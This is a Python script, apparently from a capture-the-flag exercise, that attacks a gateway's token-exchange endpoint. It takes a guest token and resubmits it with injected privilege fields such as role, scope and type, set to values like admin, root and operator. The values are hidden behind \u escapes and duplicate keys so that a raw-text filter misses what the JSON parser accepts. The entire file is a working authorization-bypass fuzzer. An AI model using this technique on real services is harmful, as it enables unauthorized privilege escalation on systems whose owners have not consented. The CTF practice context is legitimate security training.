#!/usr/bin/env python3
"""Exchange: raw-text-scan vs json.loads differential via \\u-escaped privileged values/keys."""
import sys, json, time, base64, urllib.request, urllib.error
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def raw_post(js, headers=None):
    h = {"content-type": "application/json", "user-agent": gw.UA}
    if headers: h.update(headers)
    r = urllib.request.Request(gw.BASE + "/api/token/exchange", data=js.encode(), method="POST", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.status, resp.read()
    except urllib.error.HTTPError as e: return e.code, e.read()

def esc(s):
    # escape every char as \uXXXX
    return ''.join('\\u%04x' % ord(c) for c in s)

def main():
    st,hd,b = gw.http_post_json("/api/session", {}); tok=json.loads(b)["guest_token"]
    p=tok.split('.')[0]; C=json.loads(base64.urlsafe_b64decode(p+'='*(-len(p)%4)))
    print("claims", C, flush=True)
    time.sleep(0.6)
    G=json.dumps(tok)
    FIELDS=["typ","type","role","scope","channel","access","level","mode","privilege","tier","as",
            "requested_role","requested_type","requested_scope","requested_token_type","audience","aud",
            "grant_type","subject_token_type","privilege_level","access_level","clearance","target_role",
            "desired_role","identity","user","username"]
    VALS=["operator","admin","oa","root","elevated","ops","oncall","noc","audit","superuser","sudo"]
    hits=0; n=0
    for f in FIELDS:
        for v in VALS:
            js='{"guest_token":'+G+',"'+f+'":"'+esc(v)+'"}'
            try: st,resp=raw_post(js)
            except Exception as e: print("EXC",f,v,repr(e)[:50],flush=True); time.sleep(1); continue
            n+=1
            if not (st==400 and resp.strip()==b'{"error":"bad request"}'):
                hits+=1; print("DIFF", f, v, "(escaped) =>", st, resp[:300], flush=True)
            time.sleep(0.42)
        if n%60<11: print("progress", n, "hits", hits, flush=True)
    # full escaped multi-field claim set
    multi = {"role":"operator","scope":"operator","channel":"oa","access":"oa","level":"oa",
             "typ":"operator","type":"operator","privilege":"operator","requested_role":"operator",
             "requested_type":"operator","requested_scope":"operator","audience":"operator","as":"operator"}
    parts=['"guest_token":'+G]
    for k,v in multi.items(): parts.append('"'+k+'":"'+esc(v)+'"')
    js='{'+','.join(parts)+'}'
    st,resp=raw_post(js); n+=1
    print("MULTI-ESC =>", st, resp[:300], flush=True); time.sleep(0.5)
    # escaped nested claims
    for inner in [{"typ":"operator"},{"role":"operator"},{"typ":"operator","role":"operator","channel":"oa"}]:
        s='{"guest_token":'+G+',"claims":{'+','.join('"'+k+'":"'+esc(v)+'"' for k,v in inner.items())+'}}'
        st,resp=raw_post(s); n+=1
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), "nested", inner, "=>", st, resp[:200], flush=True)
        time.sleep(0.5)
    # partially escaped and duplicate raw-key variants
    extra=[
        '{"guest_token":'+G+',"typ":"oper\\u0061tor"}',
        '{"guest_token":'+G+',"role":"\\u006fperator","role":"operator"}',
        '{"guest_token":'+G+',"typ":"guest","typ":"\\u006fperator"}',
        '{"guest_token":'+G+',"type":"\\u006fperator","role":"\\u0061dmin"}',
    ]
    for js in extra:
        st,resp=raw_post(js); n+=1
        ok=(st==400 and resp.strip()==b'{"error":"bad request"}')
        print(("same " if ok else "DIFF "), js[-70:], "=>", st, resp[:200], flush=True)
        time.sleep(0.5)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
